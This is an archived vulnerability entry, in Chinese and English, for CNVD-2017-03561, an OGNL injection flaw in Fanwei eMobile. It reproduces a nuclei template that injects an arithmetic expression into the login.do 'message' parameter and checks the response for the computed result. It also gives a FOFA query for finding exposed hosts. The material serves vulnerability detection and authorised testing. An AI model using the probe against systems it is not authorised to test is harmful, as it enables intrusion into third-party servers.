---
title: 'CNVD-2017-03561: Fanwei eMobile - OGNL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Fanwei eMobile
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2017/CNVD-2017-03561.yaml
biupoc_url: https://poc.biu.life/ti/DJfiYD2hiu-oP7TCFYfMMShUjBJ6nwuqc5fbzH6KEZSvW9G_-q-dgHhIyV1mKsk6rdmELbzorCj0Jq863TFoAzW9qGhsM0Gz
references:
- https://pentest-tools.com/vulnerabilities-exploits/fanwei-emobile-ognl-injection-cnvd-2017-03561_1426
- https://s4e.io/tools/fanwei-emobile-ognl-injection-cnvd-2017-03561
---

# CNVD-2017-03561: Fanwei eMobile - OGNL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DJfiYD2hiu-oP7TCFYfMMShUjBJ6nwuqc5fbzH6KEZSvW9G_-q-dgHhIyV1mKsk6rdmELbzorCj0Jq863TFoAzW9qGhsM0Gz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Fanwei eMobile
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fanwei eMobile contains an object graph navigation library vulnerability. An attacker can inject arbitrary JavaScript, thus possibly obtaining sensitive information from a database, modifying data, and executing unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: CNVD-2017-03561

info:
  name: Fanwei eMobile - OGNL Injection
  author: ritikchaddha
  severity: high
  description: |
    Fanwei eMobile contains an object graph navigation library vulnerability. An attacker can inject arbitrary JavaScript, thus possibly obtaining sensitive information from a database, modifying data, and executing unauthorized administrative operations in the context of the affected site.
  reference:
    - https://gitee.com/cute-guy/Penetration_Testing_POC/blob/master/%E6%B3%9B%E5%BE%AEe-mobile%20ognl%E6%B3%A8%E5%85%A5.md
    - https://reconshell.com/vulnerability-research-list/
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="泛微-eMobile"
  tags: cnvd,cnvd2017,emobile,ognl,fanwei,vuln
variables:
  num1: "{{rand_int(800000, 999999)}}"
  num2: "{{rand_int(800000, 999999)}}"
  result: "{{to_number(num1)*to_number(num2)}}"

http:
  - method: GET
    path:
      - "{{BaseURL}}/login.do?message={{num1}}*{{num2}}"
      - "{{BaseURL}}/login/login.do?message={{num1}}*{{num2}}"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "{{result}}"

      - type: status
        status:
          - 200
# digest: 490a00463044022020de98748c1d57f2d433fada54b18a5d694de50397596590fd676780994078d6022074431f0535d7762597eda2e137c90e7a608be2829164f8e202e54ea4b7ba3818:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2017-03561-fanwei-emobile-ognl-injection.yaml`](../../pocs/2025/2025_cnvd-2017-03561-fanwei-emobile-ognl-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2017/CNVD-2017-03561.yaml
- https://pentest-tools.com/vulnerabilities-exploits/fanwei-emobile-ognl-injection-cnvd-2017-03561_1426
- https://s4e.io/tools/fanwei-emobile-ognl-injection-cnvd-2017-03561
